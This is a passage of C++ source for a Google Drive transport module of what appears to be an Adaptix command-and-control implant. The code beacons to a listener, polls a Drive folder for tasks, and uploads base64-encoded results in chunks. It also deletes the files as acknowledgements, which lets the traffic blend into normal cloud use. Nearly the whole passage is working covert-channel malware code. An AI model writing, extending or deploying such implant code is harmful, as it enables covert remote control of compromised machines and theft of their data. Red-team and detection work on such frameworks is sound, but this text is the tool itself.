	CHAR url[2048];
	ULONG urlLen = 0;
	const CHAR* urlPrefix = "https://www.googleapis.com/drive/v3/files?spaces=drive&pageSize=100&orderBy=createdTime&fields=nextPageToken,files(id,name,mimeType,createdTime,modifiedTime,size,appProperties)";
	memcpy(url, urlPrefix, StrLenA(urlPrefix)); urlLen += StrLenA(urlPrefix);

	// Append &q= parameter (manually URL-encoded)
	const CHAR* qPrefix = "&q=";
	memcpy(url + urlLen, qPrefix, StrLenA(qPrefix)); urlLen += StrLenA(qPrefix);

	// q = '<folder_id>' in parents and trashed = false and appProperties has { key='adaptix_proto' and value='gdrive' }
	// We need to URL-encode this. Build it piece by piece with manual encoding.
	url[urlLen++] = '%'; url[urlLen++] = '2'; url[urlLen++] = '7'; // '
	memcpy(url + urlLen, parent_folder_id, StrLenA(parent_folder_id)); urlLen += StrLenA(parent_folder_id);
	url[urlLen++] = '%'; url[urlLen++] = '2'; url[urlLen++] = '7'; // '

	const CHAR* qmid1 = "+in+parents+and+trashed%3Dfalse+and+appProperties+has+%7B+key%3D%27adaptix_proto%27+and+value%3D%27gdrive%27+%7D";
	memcpy(url + urlLen, qmid1, StrLenA(qmid1)); urlLen += StrLenA(qmid1);
	url[urlLen] = 0;

	// Build headers
	CHAR headers[1024];
	ULONG hdrLen = 0;
	const CHAR* authPrefix = "Authorization: Bearer ";
	memcpy(headers + hdrLen, authPrefix, StrLenA(authPrefix)); hdrLen += StrLenA(authPrefix);
	memcpy(headers + hdrLen, this->access_token, StrLenA(this->access_token)); hdrLen += StrLenA(this->access_token);
	headers[hdrLen++] = '\r';
	headers[hdrLen++] = '\n';
	headers[hdrLen] = 0;

	DWORD statusCode = 0;
	BYTE* response = NULL;
	ULONG responseSize = 0;

	if (!HttpRequest(func, "GET", url, headers, NULL, 0, &response, &responseSize, &statusCode)) {
		GDRV_ERROR("ListFiles: HttpRequest GET failed (status=%d)", statusCode);
		return FALSE;
	}

	GDRV_DEBUG("ListFiles: response=%d bytes", responseSize);
	*out_response = (CHAR*)response;
	*out_responseSize = responseSize;
	return TRUE;
}

// Download file content
BOOL ConnectorGDrive::ReadFile(const CHAR* file_id, BYTE** out_content, ULONG* out_size)
{
	GDRV_DEBUG("ReadFile: file_id=%s", file_id);

	if (!file_id || StrLenA(file_id) == 0) {
		GDRV_ERROR("ReadFile: empty file_id");
		return FALSE;
	}

	// Build URL for media download
	CHAR url[512];
	ULONG urlLen = 0;
	const CHAR* urlPrefix = "https://www.googleapis.com/drive/v3/files/";
	memcpy(url, urlPrefix, StrLenA(urlPrefix)); urlLen += StrLenA(urlPrefix);
	memcpy(url + urlLen, file_id, StrLenA(file_id)); urlLen += StrLenA(file_id);
	const CHAR* urlSuffix = "?alt=media";
	memcpy(url + urlLen, urlSuffix, StrLenA(urlSuffix)); urlLen += StrLenA(urlSuffix);
	url[urlLen] = 0;

	// Build headers
	CHAR headers[1024];
	ULONG hdrLen = 0;
	const CHAR* authPrefix = "Authorization: Bearer ";
	memcpy(headers + hdrLen, authPrefix, StrLenA(authPrefix)); hdrLen += StrLenA(authPrefix);
	memcpy(headers + hdrLen, this->access_token, StrLenA(this->access_token)); hdrLen += StrLenA(this->access_token);
	headers[hdrLen++] = '\r';
	headers[hdrLen++] = '\n';
	headers[hdrLen] = 0;

	DWORD statusCode = 0;
	BYTE* response = NULL;
	ULONG responseSize = 0;

	if (!HttpRequest(func, "GET", url, headers, NULL, 0, &response, &responseSize, &statusCode)) {
		GDRV_ERROR("ReadFile: HttpRequest GET failed for %s (status=%d)", file_id, statusCode);
		return FALSE;
	}

	GDRV_DEBUG("ReadFile: downloaded %d bytes from file %s", responseSize, file_id);
	*out_content = response;
	*out_size = responseSize;
	return TRUE;
}

// Delete (ack) a file
BOOL ConnectorGDrive::DeleteFile(const CHAR* file_id)
{
	GDRV_DEBUG("DeleteFile: file_id=%s", file_id ? file_id : "(null)");

	if (!file_id || StrLenA(file_id) == 0) {
		GDRV_DEBUG("DeleteFile: empty file_id, skipping");
		return TRUE;
	}

	// Build URL
	CHAR url[512];
	ULONG urlLen = 0;
	const CHAR* urlPrefix = "https://www.googleapis.com/drive/v3/files/";
	memcpy(url, urlPrefix, StrLenA(urlPrefix)); urlLen += StrLenA(urlPrefix);
	memcpy(url + urlLen, file_id, StrLenA(file_id)); urlLen += StrLenA(file_id);
	url[urlLen] = 0;

	// Build headers
	CHAR headers[1024];
	ULONG hdrLen = 0;
	const CHAR* authPrefix = "Authorization: Bearer ";
	memcpy(headers + hdrLen, authPrefix, StrLenA(authPrefix)); hdrLen += StrLenA(authPrefix);
	memcpy(headers + hdrLen, this->access_token, StrLenA(this->access_token)); hdrLen += StrLenA(this->access_token);
	headers[hdrLen++] = '\r';
	headers[hdrLen++] = '\n';
	headers[hdrLen] = 0;

	DWORD statusCode = 0;
	BYTE* response = NULL;
	ULONG responseSize = 0;

	BOOL result = HttpRequest(func, "DELETE", url, headers, NULL, 0, &response, &responseSize, &statusCode);

	if (!result) {
		GDRV_WARN("DeleteFile: HttpRequest DELETE failed for %s (status=%d)", file_id, statusCode);
	} else {
		GDRV_INFO("DeleteFile: file %s deleted", file_id);
	}

	if (response) func->LocalFree(response);
	return result;
}

// ==================== Handshake ====================

BOOL ConnectorGDrive::DoHandshake()
{
	GDRV_INFO("DoHandshake: ========== Starting handshake ==========");

	// Verify folder_id is available
	if (!this->folder_id || StrLenA(this->folder_id) == 0) {
		GDRV_ERROR("DoHandshake: folder_id is not available (listener may not have started yet)");
		return FALSE;
	}

	// Use the real Adaptix agent_id exposed through Connector::SetAgent.
	if (!this->agent || !this->agent->info) {
		GDRV_ERROR("DoHandshake: Adaptix agent is not available");
		return FALSE;
	}
	if (this->agent_id) {
		func->LocalFree(this->agent_id);
		this->agent_id = NULL;
	}
	this->agent_id = (CHAR*)func->LocalAlloc(LMEM_FIXED, 9);
	if (!this->agent_id) {
		GDRV_ERROR("DoHandshake: failed to allocate agent_id");
		return FALSE;
	}
	ApiWin->snprintf(this->agent_id, 9, "%08x", this->agent->info->agent_id);
	GDRV_INFO("DoHandshake: agent_id=%s", this->agent_id);

	if (!EnsureAgentFolders()) {
		GDRV_ERROR("DoHandshake: failed to prepare agent/uplink folders");
		return FALSE;
	}

	// Build appProperties JSON for hello file.
	CHAR appProps[1024];
	ULONG apl = 0;
	const CHAR* ap1 = "{\"adaptix_proto\":\"gdrive\",\"direction\":\"hello\",\"agent_id\":\"";
	memcpy(appProps + apl, ap1, StrLenA(ap1)); apl += StrLenA(ap1);
	memcpy(appProps + apl, this->agent_id, StrLenA(this->agent_id)); apl += StrLenA(this->agent_id);
	const CHAR* ap2 = "\",\"created_by\":\"agent\"}";
	memcpy(appProps + apl, ap2, StrLenA(ap2)); apl += StrLenA(ap2);
	appProps[apl] = 0;

	// Create hello file with already-encrypted beat data as content.
	CHAR helloName[64];
	ApiWin->snprintf(helloName, sizeof(helloName), "clienthello.bin");

	GDRV_INFO("DoHandshake: creating hello file: %s (beat=%d bytes)", helloName, this->beat_data_size);
	CHAR* helloFileId = NULL;
	if (!CreateFile(this->uplink_folder_id, helloName, this->beat_data, this->beat_data_size, appProps, &helloFileId)) {
		GDRV_ERROR("DoHandshake: failed to create hello file");
		return FALSE;
	}
	GDRV_INFO("DoHandshake: hello file created: %s", helloFileId);
	func->LocalFree(helloFileId);

	// Wait for server hello
	GDRV_INFO("DoHandshake: waiting for server hello (timeout=%ds, poll=%ds)...",
		this->recv_timeout, this->poll_interval);
	BOOL handshakeResult = CheckServerHello();
	if (!handshakeResult) {
		GDRV_ERROR("DoHandshake: CheckServerHello failed - handshake incomplete");
	} else {
		GDRV_INFO("DoHandshake: ========== Handshake COMPLETE ==========");
	}

	return handshakeResult;
}

BOOL ConnectorGDrive::CheckServerHello()
{
	GDRV_INFO("CheckServerHello: waiting for downlink/server_hello under agent folder %s...",
		this->agent_folder_id ? this->agent_folder_id : "(null)");

	ULONG attempts = this->recv_timeout / this->poll_interval;
	if (attempts == 0) attempts = 1;

	for (ULONG i = 0; i < attempts; i++)
	{
		GDRV_DEBUG("CheckServerHello: attempt %d/%d", i+1, attempts);

		CHAR* listResp = NULL;
		ULONG listRespSize = 0;

		if (!this->downlink_folder_id) {
			FindFolder(this->agent_folder_id, "downlink", &this->downlink_folder_id);
		}

		if (this->downlink_folder_id &&
			ListFiles(this->downlink_folder_id, &listResp, &listRespSize) &&
			listResp && listRespSize > 0)
		{
			// Null-terminate for parsing
			CHAR* nullResp = (CHAR*)func->LocalAlloc(0, listRespSize + 1);
			memcpy(nullResp, listResp, listRespSize);
			nullResp[listRespSize] = 0;
			func->LocalFree(listResp);

			GDRV_DEBUG("CheckServerHello: list response parsed, looking for server_hello for agent=%s", this->agent_id);

			// Parse each file object and look for direction=server_hello + agent_id=<our_id>
			CHAR* ptr = nullResp;
			while ((ptr = StrStrA(ptr, "\"id\"")) != NULL) {
				CHAR* nextFile = StrStrA(ptr + 4, "\"id\"");
				CHAR* fileId = TransportJsonExtractStringInRange(ptr, nextFile, "id", func->LocalAlloc);
				if (!fileId) {
					ptr = nextFile ? nextFile : ptr + 4;
					continue;
				}

				// Check if this file has direction="server_hello" and our agent_id
				CHAR* dirVal = NULL;
				{
					CHAR* dirKey = StrStrA(ptr, "\"direction\"");
					if (dirKey && (!nextFile || dirKey < nextFile)) {
						dirKey += 11; // skip "direction"
						while (dirKey < ptr + 10000 && TransportIsJsonWhitespace(*dirKey)) dirKey++;
						if (*dirKey == ':') {
							dirKey++;
							while (dirKey < ptr + 10000 && TransportIsJsonWhitespace(*dirKey)) dirKey++;
							if (*dirKey == '"') {
								dirKey++;
								CHAR* dirEnd = dirKey;
								while (*dirEnd && *dirEnd != '"') dirEnd++;
								if (*dirEnd == '"') {
									ULONG dvLen = (ULONG)(dirEnd - dirKey);
									dirVal = (CHAR*)func->LocalAlloc(LPTR, dvLen + 1);
									memcpy(dirVal, dirKey, dvLen);
									dirVal[dvLen] = 0;
								}
							}
						}
					}
				}

				BOOL isServerHello = dirVal && StrCmpA(dirVal, "server_hello") == 0;
				BOOL hasOurAgentId = StrStrA(ptr, this->agent_id) != NULL;
				BOOL createdByListener = StrStrA(ptr, "\"created_by\":\"listener\"") != NULL ||
					StrStrA(ptr, "\"created_by\": \"listener\"") != NULL;

				if (dirVal) func->LocalFree(dirVal);

				if (isServerHello && hasOurAgentId && createdByListener) {
					GDRV_INFO("CheckServerHello: FOUND server_hello on attempt %d! file_id=%s", i+1, fileId);

					// Store server_hello_id for cleanup
					if (this->server_hello_id) func->LocalFree(this->server_hello_id);
					this->server_hello_id = fileId;

					// Delete the server_hello file (ack)
					DeleteFile(this->server_hello_id);

					func->LocalFree(nullResp);
					GDRV_INFO("CheckServerHello: handshake confirmed");
					return TRUE;
				}

				func->LocalFree(fileId);
				ptr = nextFile ? nextFile : ptr + 4;
			}

			func->LocalFree(nullResp);
		}
		else {
			GDRV_WARN("CheckServerHello: ListFiles failed on attempt %d", i+1);
		}

		GDRV_DEBUG("CheckServerHello: sleeping %dms before next attempt...", this->poll_interval * 1000);
		::Sleep(this->poll_interval * 1000);
	}

	GDRV_ERROR("CheckServerHello: TIMEOUT after %d attempts", attempts);
	return FALSE;
}

// ==================== SendData / RecvDataInternal ====================

BOOL ConnectorGDrive::SendData(const BYTE* data, ULONG size)
{
	GDRV_DEBUG("SendData: sending %d bytes", size);

	if (!this->uplink_folder_id) {
		GDRV_ERROR("SendData: no uplink_folder_id");
		return FALSE;
	}

	// Encode data as base64
	CHAR* encoded = TransportBase64Encode(data, size, this->func->LocalAlloc);
	if (!encoded) {
		GDRV_ERROR("SendData: failed to base64-encode %d bytes", size);
		return FALSE;
	}

	ULONG encLen = StrLenA(encoded);

	// Check if chunking is needed
	ULONG chunkSizeBytes = this->chunk_size_kib * 1024;
	if (encLen > chunkSizeBytes) {
		GDRV_INFO("SendData: oversized message (%d chars), chunking...", encLen);
		BOOL result = SendDataChunked(data, size);
		func->LocalFree(encoded);
		return result;
	}

	// Generate message ID
	CHAR msgId[17];
	{
		ULONG r1 = GenerateRandom32();
		ULONG r2 = GenerateRandom32();
		const CHAR hc[] = "0123456789abcdef";
		for (int i = 0; i < 8; i++) {
			msgId[i] = hc[(r1 >> (i * 4)) & 0xF];
			msgId[i + 8] = hc[(r2 >> (i * 4)) & 0xF];
		}
		msgId[16] = 0;
	}

	// Determine direction: empty data = heartbeat, non-empty = result
	const CHAR* direction = (size == 0) ? "heartbeat" : "result";

	// Build appProperties
	CHAR appProps[1024];
	ULONG apl = 0;
	ApiWin->snprintf(appProps + apl, sizeof(appProps) - apl,
		"{\"adaptix_proto\":\"gdrive\",\"direction\":\"%s\",\"agent_id\":\"%s\",\"msg_id\":\"%s\",\"created_by\":\"agent\"}",
		direction, this->agent_id, msgId);

	GDRV_DEBUG("SendData: direction=%s, msg_id=%s, encoded=%d chars", direction, msgId, encLen);

	CHAR fileName[64];
	ApiWin->snprintf(fileName, sizeof(fileName), "%s_%s.bin", direction, msgId);

	CHAR* fileId = NULL;
	BOOL result = CreateFile(this->uplink_folder_id, fileName, (const BYTE*)encoded, encLen, appProps, &fileId);
	if (fileId) func->LocalFree(fileId);
	func->LocalFree(encoded);

	if (result) {
		GDRV_DEBUG("SendData: %s file created, msg_id=%s", direction, msgId);
	} else {
		GDRV_ERROR("SendData: failed to create %s file", direction);
	}

	return result;
}

BOOL ConnectorGDrive::SendDataChunked(const BYTE* data, ULONG size)
{
	// Encode data as base64
	CHAR* encoded = TransportBase64Encode(data, size, this->func->LocalAlloc);
	if (!encoded) {
		GDRV_ERROR("SendDataChunked: failed to base64-encode %d bytes", size);
		return FALSE;
	}

	ULONG encLen = StrLenA(encoded);
	ULONG chunkSizeBytes = this->chunk_size_kib * 1024;
	ULONG total = (encLen + chunkSizeBytes - 1) / chunkSizeBytes;

	GDRV_INFO("SendDataChunked: splitting %d chars into %d chunks of %d bytes",
		encLen, total, chunkSizeBytes);

	// Generate message ID
	CHAR msgId[17];
	{
		ULONG r1 = GenerateRandom32();
		ULONG r2 = GenerateRandom32();
		const CHAR hc[] = "0123456789abcdef";
		for (int i = 0; i < 8; i++) {
			msgId[i] = hc[(r1 >> (i * 4)) & 0xF];
			msgId[i + 8] = hc[(r2 >> (i * 4)) & 0xF];
		}
		msgId[16] = 0;
	}

	for (ULONG seq = 0; seq < total; seq++) {
		ULONG start = seq * chunkSizeBytes;
		ULONG chunkSize = encLen - start;
		if (chunkSize > chunkSizeBytes) chunkSize = chunkSizeBytes;

		// Build chunk content (just the substring, no allocation needed)
		CHAR* chunkData = encoded + start;

		// Build appProperties with chunk metadata
		CHAR appProps[1024];
		ApiWin->snprintf(appProps, sizeof(appProps),
			"{\"adaptix_proto\":\"gdrive\",\"direction\":\"result\",\"agent_id\":\"%s\",\"msg_id\":\"%s\",\"chunk_index\":\"%d\",\"chunk_total\":\"%d\",\"created_by\":\"agent\"}",
			this->agent_id, msgId, seq, total);

		CHAR fileName[64];
		ApiWin->snprintf(fileName, sizeof(fileName), "result_%s_%d.bin", msgId, seq);

		CHAR* fileId = NULL;
		BOOL result = CreateFile(this->uplink_folder_id, fileName, (const BYTE*)chunkData, chunkSize, appProps, &fileId);
		if (fileId) func->LocalFree(fileId);

		if (!result) {
			GDRV_ERROR("SendDataChunked: failed to create chunk %d/%d", seq + 1, total);
			func->LocalFree(encoded);
			return FALSE;
		}
		GDRV_DEBUG("SendDataChunked: sent chunk %d/%d msg=%s", seq + 1, total, msgId);

		// Small delay between chunks to avoid rate limiting
		if (seq + 1 < total) ::Sleep(200);
	}

	func->LocalFree(encoded);
	GDRV_INFO("SendDataChunked: all %d chunks sent", total);
	return TRUE;
}

BOOL ConnectorGDrive::RecvDataInternal()
{
	GDRV_DEBUG("RecvDataInternal: polling downlink folder %s for task files...",
		this->downlink_folder_id ? this->downlink_folder_id : "(null)");
	this->last_recv_poll_ok = FALSE;

	if (!this->downlink_folder_id) {
		GDRV_WARN("RecvDataInternal: no downlink_folder_id");
		return FALSE;
	}

	CHAR* listResp = NULL;
	ULONG listRespSize = 0;

	if (!ListFiles(this->downlink_folder_id, &listResp, &listRespSize) || !listResp || listRespSize == 0) {
		GDRV_DEBUG("RecvDataInternal: no files listed");
		if (listResp) func->LocalFree(listResp);
		return FALSE;
	}

	// Null-terminate for parsing
	CHAR* nullResp = (CHAR*)func->LocalAlloc(0, listRespSize + 1);
	if (!nullResp) {
		GDRV_ERROR("RecvDataInternal: failed to allocate list response buffer");
		func->LocalFree(listResp);
		return FALSE;
	}
	memcpy(nullResp, listResp, listRespSize);
	nullResp[listRespSize] = 0;
	func->LocalFree(listResp);
	this->last_recv_poll_ok = TRUE;

	BOOL hasData = FALSE;

	// Collect all task files for this agent
	CHAR* ptr = nullResp;
	while ((ptr = StrStrA(ptr, "\"id\"")) != NULL) {
		CHAR* nextFile = StrStrA(ptr + 4, "\"id\"");
		CHAR* fileId = TransportJsonExtractStringInRange(ptr, nextFile, "id", func->LocalAlloc);
		if (!fileId) {
			ptr = nextFile ? nextFile : ptr + 4;
			continue;
		}

		// Parse routing properties only inside the current file object. Searching
		// from ptr to the end of the JSON can accidentally match a later file
		// belonging to another agent.
		CHAR* directionValue = TransportJsonExtractStringInRange(
			ptr, nextFile, "direction", func->LocalAlloc);
		CHAR* agentValue = TransportJsonExtractStringInRange(
			ptr, nextFile, "agent_id", func->LocalAlloc);
		CHAR* createdByValue = TransportJsonExtractStringInRange(
			ptr, nextFile, "created_by", func->LocalAlloc);
		BOOL hasDirectionTask = directionValue && StrCmpA(directionValue, "task") == 0;
		BOOL hasOurAgentId = agentValue && StrCmpA(agentValue, this->agent_id) == 0;
		BOOL createdByListener = createdByValue && StrCmpA(createdByValue, "listener") == 0;
		if (directionValue) func->LocalFree(directionValue);
		if (agentValue) func->LocalFree(agentValue);
		if (createdByValue) func->LocalFree(createdByValue);

		if (!hasDirectionTask || !hasOurAgentId || !createdByListener) {
			func->LocalFree(fileId);
			ptr = nextFile ? nextFile : ptr + 4;
			continue;
		}

		GDRV_INFO("RecvDataInternal: found task file id=%s", fileId);

		// Parse chunk metadata
		CHAR* chunkIdxStr = TransportJsonExtractStringInRange(ptr, nextFile, "chunk_index", func->LocalAlloc);
		CHAR* chunkTotStr = TransportJsonExtractStringInRange(ptr, nextFile, "chunk_total", func->LocalAlloc);
		CHAR* msgId = TransportJsonExtractStringInRange(ptr, nextFile, "msg_id", func->LocalAlloc);

		if (chunkIdxStr && chunkTotStr) {
			// Chunked task file
			ULONG seq = (ULONG)atoi(chunkIdxStr);
			ULONG total = (ULONG)atoi(chunkTotStr);

			if (total < 1 || total > 65536 || seq >= total) {
				GDRV_WARN("RecvDataInternal: invalid chunk header seq=%d total=%d", seq, total);
				DeleteFile(fileId);
				func->LocalFree(fileId);
				if (chunkIdxStr) func->LocalFree(chunkIdxStr);
				if (chunkTotStr) func->LocalFree(chunkTotStr);
				if (msgId) func->LocalFree(msgId);
				ptr = nextFile ? nextFile : ptr + 4;
				continue;
			}

			if (!msgId) {
				msgId = (CHAR*)func->LocalAlloc(LPTR, 17);
				ApiWin->snprintf(msgId, 17, "chunk_%d", seq);
			}

			// Initialize or verify chunk state
			if (!this->chunk_msg_id || StrCmpA(this->chunk_msg_id, msgId) != 0 || this->chunk_total != total) {
				ResetChunkState();
				this->chunk_msg_id = (CHAR*)func->LocalAlloc(LPTR, StrLenA(msgId) + 1);
				this->chunk_received = (BYTE*)func->LocalAlloc(LPTR, sizeof(BYTE) * total);
				this->chunk_part_sizes = (ULONG*)func->LocalAlloc(LPTR, sizeof(ULONG) * total);
				this->chunk_file_ids = (CHAR**)func->LocalAlloc(LPTR, sizeof(CHAR*) * total);
				if (!this->chunk_msg_id || !this->chunk_received || !this->chunk_part_sizes ||
					!this->chunk_file_ids) {
					GDRV_ERROR("RecvDataInternal: failed to allocate chunk state for %d chunks", total);
					ResetChunkState();
					func->LocalFree(fileId);
					if (chunkIdxStr) func->LocalFree(chunkIdxStr);
					if (chunkTotStr) func->LocalFree(chunkTotStr);
					if (msgId) func->LocalFree(msgId);
					ptr = nextFile ? nextFile : ptr + 4;
					continue;
				}
				memcpy(this->chunk_msg_id, msgId, StrLenA(msgId) + 1);
				this->chunk_total = total;
				this->chunk_count = 0;
				if (!OpenChunkTempFile(msgId)) {
					GDRV_ERROR("RecvDataInternal: failed to create chunk temp file for msg=%s", msgId);
					ResetChunkState();
					func->LocalFree(fileId);
					if (chunkIdxStr) func->LocalFree(chunkIdxStr);
					if (chunkTotStr) func->LocalFree(chunkTotStr);
					if (msgId) func->LocalFree(msgId);
					ptr = nextFile ? nextFile : ptr + 4;
					continue;
				}
			}

			// Do not download a chunk again while waiting for the remaining files.
			if (this->chunk_received[seq]) {
				GDRV_DEBUG("RecvDataInternal: chunk %d/%d already staged for msg=%s",
					seq + 1, total, msgId);
			} else {
				BYTE* chunkContent = NULL;
				ULONG chunkSize = 0;
				if (!ReadFile(fileId, &chunkContent, &chunkSize)) {
					GDRV_ERROR("RecvDataInternal: failed to read chunk file %s", fileId);
					this->last_recv_poll_ok = FALSE;
					func->LocalFree(fileId);
					if (chunkIdxStr) func->LocalFree(chunkIdxStr);
					if (chunkTotStr) func->LocalFree(chunkTotStr);
					if (msgId) func->LocalFree(msgId);
					ptr = nextFile ? nextFile : ptr + 4;
					continue;
				}

				// HttpRequest keeps one trailing NUL outside chunkSize, so each
				// Base64 chunk can be decoded independently and released.
				ULONG decodedSize = 0;
				BYTE* decoded = TransportBase64Decode(
					(CHAR*)chunkContent,
					&decodedSize,
					this->func->LocalAlloc,
					this->func->LocalFree);
				func->LocalFree(chunkContent);

				ULONGLONG encodedStride = (ULONGLONG)this->chunk_size_kib * 1024ULL;
				ULONGLONG rawStride = (encodedStride / 4ULL) * 3ULL;
				BOOL validDecodedSize = decoded && decodedSize > 0 &&
					(seq + 1 == total || decodedSize == rawStride);
				if (!validDecodedSize) {
					GDRV_ERROR("RecvDataInternal: invalid decoded chunk %d/%d size=%u expected=%llu",
						seq + 1, total, decodedSize, (unsigned long long)rawStride);
					if (decoded) func->LocalFree(decoded);
					func->LocalFree(fileId);
					if (chunkIdxStr) func->LocalFree(chunkIdxStr);
					if (chunkTotStr) func->LocalFree(chunkTotStr);
					if (msgId) func->LocalFree(msgId);
					ptr = nextFile ? nextFile : ptr + 4;
					continue;
				}

				if (!WriteChunkToTempFile(seq, decoded, decodedSize)) {
					GDRV_ERROR("RecvDataInternal: failed to stage decoded chunk %d/%d", seq + 1, total);
					func->LocalFree(decoded);
					func->LocalFree(fileId);
					if (chunkIdxStr) func->LocalFree(chunkIdxStr);
					if (chunkTotStr) func->LocalFree(chunkTotStr);
					if (msgId) func->LocalFree(msgId);
					ptr = nextFile ? nextFile : ptr + 4;
					continue;
				}
				func->LocalFree(decoded);

				CHAR* storedFileId = (CHAR*)func->LocalAlloc(LPTR, StrLenA(fileId) + 1);
				if (!storedFileId) {
					GDRV_ERROR("RecvDataInternal: failed to retain file id for chunk %d/%d",
						seq + 1, total);
					func->LocalFree(fileId);
					if (chunkIdxStr) func->LocalFree(chunkIdxStr);
					if (chunkTotStr) func->LocalFree(chunkTotStr);
					if (msgId) func->LocalFree(msgId);
					ptr = nextFile ? nextFile : ptr + 4;
					continue;
				}
				memcpy(storedFileId, fileId, StrLenA(fileId) + 1);
				this->chunk_received[seq] = 1;
				this->chunk_part_sizes[seq] = decodedSize;
				this->chunk_file_ids[seq] = storedFileId;
				this->chunk_count++;
				GDRV_DEBUG("RecvDataInternal: decoded and staged task chunk %d/%d (%u bytes) msg=%s",
					seq + 1, total, decodedSize, msgId);
			}

			if (this->chunk_count == this->chunk_total) {
				BYTE* assembled = NULL;
				ULONG assembledSize = 0;
				if (ReadChunkTempFile(&assembled, &assembledSize)) {
					if (this->recv_buffer) func->LocalFree(this->recv_buffer);
					this->recv_buffer = assembled;
					this->recv_size_val = assembledSize;
					hasData = TRUE;
					GDRV_INFO("RecvDataInternal: loaded %u-byte message from disk staging (%u chunks) msg=%s",
						assembledSize, this->chunk_total, msgId);
				} else {
					GDRV_ERROR("RecvDataInternal: failed to read completed disk-staged message");
				}

				if (hasData) {
					for (ULONG p = 0; p < this->chunk_total; p++) {
						if (this->chunk_file_ids[p]) DeleteFile(this->chunk_file_ids[p]);
					}
					ResetChunkState();
				} else {
					GDRV_WARN("RecvDataInternal: full chunk set received but reassembly failed, keeping Drive chunks for retry");
					ResetChunkState();
				}
			}
		} else {
			// Single-file task (no chunk metadata)
			BYTE* content = NULL;
			ULONG contentSize = 0;

			if (!ReadFile(fileId, &content, &contentSize)) {
				GDRV_ERROR("RecvDataInternal: failed to read task file %s", fileId);
				this->last_recv_poll_ok = FALSE;
				func->LocalFree(fileId);
				if (chunkIdxStr) func->LocalFree(chunkIdxStr);
				if (chunkTotStr) func->LocalFree(chunkTotStr);
				if (msgId) func->LocalFree(msgId);
				ptr = nextFile ? nextFile : ptr + 4;
				continue;
			}

			if (contentSize == 0) {
				// Empty heartbeat
				GDRV_INFO("RecvDataInternal: received empty task file");
				if (this->recv_buffer) func->LocalFree(this->recv_buffer);
				this->recv_buffer = NULL;
				this->recv_size_val = 0;
				hasData = TRUE;
				DeleteFile(fileId);
			} else {
				// HttpRequest reserves a trailing NUL, so decode directly without
				// allocating and copying a second copy of the response.
				ULONG decodedSize = 0;
				BYTE* decoded = TransportBase64Decode(
					(CHAR*)content,
					&decodedSize,
					this->func->LocalAlloc,
					this->func->LocalFree);
				func->LocalFree(content);

				if (decoded && decodedSize > 0) {
					GDRV_INFO("RecvDataInternal: decoded %d bytes from task file", decodedSize);
					if (this->recv_buffer) func->LocalFree(this->recv_buffer);
					this->recv_buffer = decoded;
					this->recv_size_val = decodedSize;
					hasData = TRUE;
					DeleteFile(fileId);
				} else {
					GDRV_ERROR("RecvDataInternal: failed to decode task file content");
				}
			}
		}

		func->LocalFree(fileId);
		if (chunkIdxStr) func->LocalFree(chunkIdxStr);
		if (chunkTotStr) func->LocalFree(chunkTotStr);
		if (msgId) func->LocalFree(msgId);

		if (hasData) break; // Process one task file per cycle
		ptr = nextFile ? nextFile : ptr + 4;
	}

	func->LocalFree(nullResp);
	GDRV_DEBUG("RecvDataInternal: result=%d (recv_size=%d)", hasData, this->recv_size_val);
	return hasData;
}
